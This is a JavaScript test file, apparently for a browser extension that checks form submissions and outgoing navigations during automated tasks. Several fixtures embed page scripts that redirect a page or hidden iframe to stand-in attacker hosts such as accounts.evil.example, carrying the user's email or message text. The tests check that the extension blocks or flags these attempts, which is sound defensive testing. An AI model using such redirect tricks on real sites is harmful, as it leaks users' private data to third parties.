    const r = await press(c, "message", { does: "f.target='fr';f.submit()", more: "<iframe name=fr hidden></iframe>", request: OWN, says: () => "no", ends: true });
    await pause(1500);
    const { targetId } = (await c.send("Target.getTargets")).targetInfos.find((t) => t.type === "service_worker" && t.url.includes(c.id));
    await c.send("Target.closeTarget", { targetId });
    await until(async () => !(await c.send("Target.getTargets")).targetInfos.some((t) => t.targetId === targetId), 5000, "the worker to end");
    panel = await c.panel();
    await pause(1500);
    await c.findWorker();
    // In a new frame no script of ours listens, so only the rule of Chrome is left.
    const frame = (query) => c.look(`${r.host}/`, `document.body.appendChild(Object.assign(document.createElement("iframe"), { src: "${EVIL}?${query}" })) && 1`);
    await frame("t=" + encodeURIComponent("See you at five on Monday"));
    await pause(700);
    await frame("order=7");
    await until(() => evil(c).some((l) => l.includes("order=7")), 3000, "an address that carries nothing");
    assert.ok(!evil(c).some((l) => l.includes("five")), `${evil(c)}`);
  } finally {
    panel = shared;
    await c.stop();
  }
});

test("a mail to oneself: the service may pass the address between its own hosts, and no other owner gets it", { timeout: 240_000 }, async () => {
  const c = at();
  const wrong = [];
  const ME = `<form id=f method=post action="/sent"><input name=to aria-label=To value="me@corp.example"><textarea name=body aria-label=Message>Remember the milk on Monday</textarea><button type=button onclick="DOES">Send</button></form><iframe name=fr hidden></iframe>`;
  const request = "Send me@corp.example this: Remember the milk on Monday";
  const WHERE = { "a page": (to) => `location.href='${to}'`, "a frame": (to) => `document.querySelector('iframe').src='${to}'` };
  for (const when of ["during the task", "after the end"]) for (const [how, go] of Object.entries(WHERE)) for (const isOwn of [true, false]) {
    const host = `mail.dest${n + 1}.example`;
    const other = isOwn ? `accounts.dest${n + 1}.example` : "accounts.evil.example";
    c.web.page(`${other}/in`, "<title>in</title>Signed in");
    const ends = when === "after the end";
    const r = await press(c, "message", { host, allowed: [other], request, page: ME.replace("DOES", `f.target='fr';f.submit();setTimeout(()=>{window.tried=1;${go(`http://${other}/in?login_hint=me@corp.example`)}},${ends ? 3000 : 1500})`), rest: ends ? 0 : 3000, ends, says: () => "no" });
    if (ends) await c.worker(`await chrome.tabs.update((await chrome.tabs.query({url:"http://${host}/*"}))[0].id,{active:true})`), await pause(4500);
    const came = c.web.log.filter((l) => l.startsWith(`GET ${other}/in`)).length;
    const name = `${when}, ${how}, ${isOwn ? "the same owner" : "another owner"}`;
    if (came !== (isOwn ? 1 : 0)) wrong.push(`${name}: came ${came} ${r.asked.join(" || ")} ${r.text}`);
    if (isOwn && r.asked.length) wrong.push(`${name}: ${r.asked.join(" || ")}`);
    if (!isOwn && !ends && !r.asked.length && !/Touchdown stopped it/.test(r.text)) wrong.push(`${name}: nobody heard of it. ${r.text}`);
  }
  assert.deepEqual(wrong, []);
});

test("after the end, an address that the user types is let go, also with the message in it", { timeout: 60_000 }, async () => {
  const c = at();
  c.web.page("search.example/", "<title>found</title>Found");
  for (const words of ["dana@corp.example", "See you at five on Monday"]) {
    const r = await press(c, "message", { request: OWN, does: "f.target='fr';f.submit()", more: "<iframe name=fr hidden></iframe>", says: () => "no", ends: true });
    await pause(1500);
    const [count] = await c.worker(`const [t]=await chrome.tabs.query({url:"http://${r.host}/*"}); return [(await chrome.declarativeNetRequest.getSessionRules()).filter((x)=>x.condition.tabIds?.includes(t.id)).length]`);
    assert.equal(count, 3, "forms, the text and the recipient");
    const s = await c.attach((await c.send("Target.getTargets")).targetInfos.find((t) => t.type === "page" && t.url.includes(r.host)).targetId);
    await c.send("Page.navigate", { url: `http://search.example/?q=${encodeURIComponent(words)}`, transitionType: "typed" }, s);
    await until(() => c.web.log.some((l) => l.startsWith("GET search.example/?q=")), 3000, `the search for ${words}`);
  }
});

test("the files in the form of a script button stand on the card, and another or a missing one is a new question", { timeout: 200_000 }, async () => {
  const c = at();
  const put = (words, name) => `{const d=new DataTransfer();d.items.add(new File(['${words}'],'${name}',{type:'text/plain',lastModified:1}));f.elements.file.files=d.files}`;
  const page = (does) => `<form id=f method=post action="/sent" enctype=multipart/form-data>${KINDS.message.fields}<input type=file name=file aria-label=File><button type=button onclick="${does}">Send</button></form><script>${put("one", "plan.txt")}</script>`;
  const wrong = [];
  for (const mode of ["auto", "ask"]) for (const [name, does, shows] of [
    ["unchanged", "f.submit()", null], ["unchanged, requestSubmit()", "f.requestSubmit()", null], ["dropped", "f.elements.file.value='';f.submit()", /plan\.txt is gone/],
    ["another one", `${put("one", "other.txt")};f.submit()`, /other\.txt/], ["the same name", `${put("two", "plan.txt")};f.submit()`, /did not send the form/],
  ]) {
    const r = await press(c, "message", { mode, page: page(does), says: (card, i) => (i ? "no" : "yes") });
    const posts = c.web.log.filter((l) => l.startsWith("POST"));
    if (!/File\nplan\.txt/.test(r.asked[0])) wrong.push(`${mode}, ${name}: the first card: ${r.asked[0]}`);
    if (!shows ? r.asked.length !== 1 || posts.length !== 1 || !posts[0].includes("plan.txt") : posts.length || r.asked.length !== 2 || !shows.test(r.asked[1])) wrong.push(`${mode}, ${name}: ${r.asked.slice(1).join(" || ")} ${posts}`);
  }
  // The user's own words do not name the file, so somebody looks at it.
  const heard = [];
  const r = await press(c, "message", { page: page("f.submit()"), request: "Send dana@corp.example this: See you at five on Monday", review: (q) => heard.push(q.text), says: () => "no" });
  if (r.asked.length || !heard.some((t) => t.includes("plan.txt"))) wrong.push(`own words: ${r.asked.join(" || ")} ${heard}`);
  assert.deepEqual(wrong, []);
});
